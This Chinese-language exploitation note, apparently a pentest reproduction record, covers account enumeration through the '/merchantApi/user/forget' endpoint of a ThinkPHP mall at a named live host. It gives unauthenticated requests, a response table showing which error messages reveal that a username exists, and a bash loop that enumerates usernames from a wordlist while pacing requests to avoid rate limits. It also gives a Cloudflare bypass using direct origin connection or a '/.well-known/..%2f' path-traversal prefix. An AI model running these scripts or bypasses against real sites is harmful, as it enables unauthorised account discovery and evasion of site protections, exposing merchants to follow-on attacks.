# 鲸商城PRO /merchantApi/user/forget 用户名存在性 oracle（账号枚举）

## 前置条件

- 目标为鲸商城 PRO 类 ThinkPHP 商城：商户端 `/merchantApi/*`、买家端 `/shopApi/*`、后台 `/index.php/adminApi/*`。
- 无需任何凭据 / Cookie / Token。
- 请求必须是 `Content-Type: application/json`，字段名 `username`。
- 目标在 Cloudflare 后：优先 `curl --noproxy '*'` 直连源站；若仍被 Managed Challenge 拦（403 + `cf-mitigated: challenge`），改用 `/.well-known/..%2f` 前缀旁路（curl 需 `--path-as-is`）。

## 复现请求

### 1) 基线：不存在的用户名

```http
POST /merchantApi/user/forget HTTP/1.1
Host: f.sdyck.com
Content-Type: application/json

{"username":"zz_not_exist_zz"}
```

```http
HTTP/2 200
{"code":0,"msg":"用户名不存在","data":null}
```

### 2) 存在的商户账号：流程推进到密码长度校验

```http
POST /merchantApi/user/forget HTTP/1.1
Host: f.sdyck.com
Content-Type: application/json

{"username":"<VALID_MERCHANT_USER>"}
```

> `<VALID_MERCHANT_USER>` = 实测前已确认存在的商户账号，原值按入库规范脱敏。

```http
HTTP/2 200
{"code":0,"msg":"密码不能少于6位","data":null}
```

### 3) 补全改密参数：卡在短信验证码（证明本接口不能直接重置）

```http
POST /merchantApi/user/forget HTTP/1.1
Host: f.sdyck.com
Content-Type: application/json

{"username":"<VALID_MERCHANT_USER>","password":"Xx123456","repeat_password":"Xx123456"}
```

```http
HTTP/2 200
{"code":0,"msg":"手机验证码不正确","data":null}
```

## 判据表

| 响应 msg | 判定 |
|---|---|
| `用户名不存在` | 账号**不存在** |
| `密码不能少于6位` | 账号**存在**（流程已进入改密分支） |
| `手机验证码不正确` | 账号**存在**，且本链受短信码保护 |

## 批量枚举脚本（bash）

```bash
TARGET=https://f.sdyck.com
for u in $(cat names.txt); do
  body=$(curl -sk --noproxy '*' \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"$u\"}" \
    "$TARGET/merchantApi/user/forget")
  case "$body" in
    *用户名不存在*) echo "ABSENT  $u" ;;
    *密码不能少于6位*|*手机验证码不正确*) echo "EXISTS  $u" ;;
    *) echo "UNKNOWN $u -> $body" ;;
  esac
  sleep 3.6
done
```

## 经 Cloudflare 时（平台代理环境）的旁路调用

```bash
curl --path-as-is -sk \
  -H 'Content-Type: application/json' \
  -d '{"username":"zz_not_exist_zz"}' \
  "https://f.sdyck.com/.well-known/..%2fmerchantApi/user/forget"
```

## 失败时的常见原因

- 未带 `Content-Type: application/json`：后端取不到 `username`，返回通用错误，误判为接口不存在。
- 走平台代理未直连：先吃到 Cloudflare 403 challenge，看起来像「接口挂了」。
- 请求过快：触发限速/风控，文案异常；建议间隔 >=3.6s，串行执行。
- 字段名错误（`user` / `account` / `loginName`）：一律落入「用户名不存在」的假阴性分支。
- 把本接口当任意改密用：第 3 步已证明强制手机验证码，此路不通，价值仅在枚举。